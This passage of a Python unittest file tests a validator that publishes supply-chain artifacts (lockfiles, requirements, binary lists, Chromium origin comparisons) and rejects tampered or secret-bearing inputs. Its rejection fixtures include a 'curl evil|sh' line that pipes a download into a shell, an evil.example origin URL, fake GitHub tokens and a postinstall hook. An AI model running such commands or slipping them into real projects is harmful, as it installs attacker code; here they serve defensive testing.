        (res, n), _ = self.pub("tests", bad); self.assertEqual(n, 1)
    def prep(self, **over):
        f = {"out/r0-package-lock.json": lockfile(), "out/rules-tests-package-lock.json": lockfile(),
             "out/requirements.txt": "# Reviewed Python requirements for the emulator client tests (revision 23). Wheels only, hashes pinned.\nplaywright==1.59.0 --hash=sha256:" + "a" * 64 + "\n",
             "out/binaries-candidates.json": json.dumps([{"name": "chromium", "kind": "zip", "url": "https://cdn.playwright.dev/x.zip", "dest": ".cache/ms-playwright/chromium-1", "sha256": "b" * 64, "size": 3,
                                                          "provenance": {"type": "none", "risk_acceptance": None}}]),
             "out/chromium-origin-comparison.json": json.dumps([CMP_OK])}
        f.update(over); return bundle("prepare", f)
    def test_prepare_good(self):
        (res, bad), out = self.pub("prepare", self.prep()); self.assertEqual(bad, 0, res); self.assertEqual(len(os.listdir(out)), 5)
        self.assertEqual(open(os.path.join(out, "r0-package-lock.json")).read(), lockfile(), "verbatim when valid")
    def test_prepare_sensitive_or_unexpected_rejected(self):
        cases = {"email in lockfile": {"out/r0-package-lock.json": lockfile(deprecated=None, extra_entry={"deprecated": "contact me@gmail.com"})},
                 "token in lockfile": {"out/r0-package-lock.json": lockfile(extra_entry={"deprecated": "ghp_" + "a" * 36})},
                 "unexpected entry key": {"out/r0-package-lock.json": lockfile(extra_entry={"scripts": {"postinstall": "x"}})},
                 "control chars": {"out/r0-package-lock.json": lockfile(extra_entry={"deprecated": "\x1b[31m"})},
                 "range version": {"out/rules-tests-package-lock.json": lockfile().replace('"version": "12.19.0"', '"version": "12.20.0"')},
                 "requirements extra line": {"out/requirements.txt": "# Reviewed Python requirements x\nplaywright==1.59.0 --hash=sha256:" + "a" * 64 + "\ncurl evil|sh\n"},
                 "requirements no header": {"out/requirements.txt": "playwright==1.59.0 --hash=sha256:" + "a" * 64 + "\n"},
                 "binaries extra key": {"out/binaries-candidates.json": json.dumps([{"name": "c", "kind": "zip", "url": "https://x/y", "dest": "d", "sha256": "b" * 64, "size": 1, "x": 1}])},
                 "binaries bad hash": {"out/binaries-candidates.json": json.dumps([{"name": "c", "kind": "zip", "url": "https://x/y", "dest": "d", "sha256": "B" * 64, "size": 1, "provenance": {"type": "none", "risk_acceptance": None}}])},
                 "binaries pre-accepted risk": {"out/binaries-candidates.json": json.dumps([{"name": "c", "kind": "zip", "url": "https://x/y", "dest": "d", "sha256": "b" * 64, "size": 1, "provenance": {"type": "none", "risk_acceptance": "issue-10#1234567"}}])},
                 "comparison mismatch": {"out/chromium-origin-comparison.json": json.dumps([dict(CMP_OK, origin_sha256="b" * 64, match=False)])},
                 "comparison forged match": {"out/chromium-origin-comparison.json": json.dumps([dict(CMP_OK, origin_size=10)])},
                 "comparison other origin": {"out/chromium-origin-comparison.json": json.dumps([dict(CMP_OK, origin_url="https://evil.example/chrome-for-testing-public/x.zip")])},
                 "comparison extra key": {"out/chromium-origin-comparison.json": json.dumps([dict(CMP_OK, note="x")])},
                 "comparison other platform": {"out/chromium-origin-comparison.json": json.dumps([dict(CMP_OK, platform="mac-arm64")])},
                 "binaries no provenance": {"out/binaries-candidates.json": json.dumps([{"name": "c", "kind": "zip", "url": "https://x/y", "dest": "d", "sha256": "b" * 64, "size": 1, "provenance": None}])}}
        for why, over in cases.items():
            (res, bad), out = self.pub("prepare", self.prep(**over))
            self.assertGreaterEqual(bad, 1, why)
    def test_nothing_echoed(self):
        secret_line = "not ok 1 - leak ghp_" + "q" * 36
        raw = bundle("tests", {"logs/summary.json": json.dumps(summary(verdict="FAIL", why=["exit 1"], exit=1, first_fail="x"))})
        p = os.path.join(tempfile.mkdtemp(), "b.json"); open(p, "wb").write(raw)
        rc, out = quiet(EP.main, ["tests", p, os.path.join(tempfile.mkdtemp(), "ev"), "--run-status", runstatus("tests"), "--class-out", os.path.join(tempfile.mkdtemp(), "o")])
        self.assertEqual(rc, 0); self.assertNotIn("not ok", out); self.assertRegex(out, r"published \d+ bytes sha256 [0-9a-f]{64}")
        raw = bundle("prepare", {"out/r0-package-lock.json": lockfile(extra_entry={"deprecated": secret_line})}); open(p, "wb").write(raw)
        rc, out = quiet(EP.main, ["prepare", p, os.path.join(tempfile.mkdtemp(), "ev"), "--run-status", runstatus("prepare"), "--class-out", os.path.join(tempfile.mkdtemp(), "o")])
        self.assertEqual(rc, 1); self.assertNotIn("ghp_", out); self.assertNotIn("leak", out)

if __name__ == "__main__":
    unittest.main()
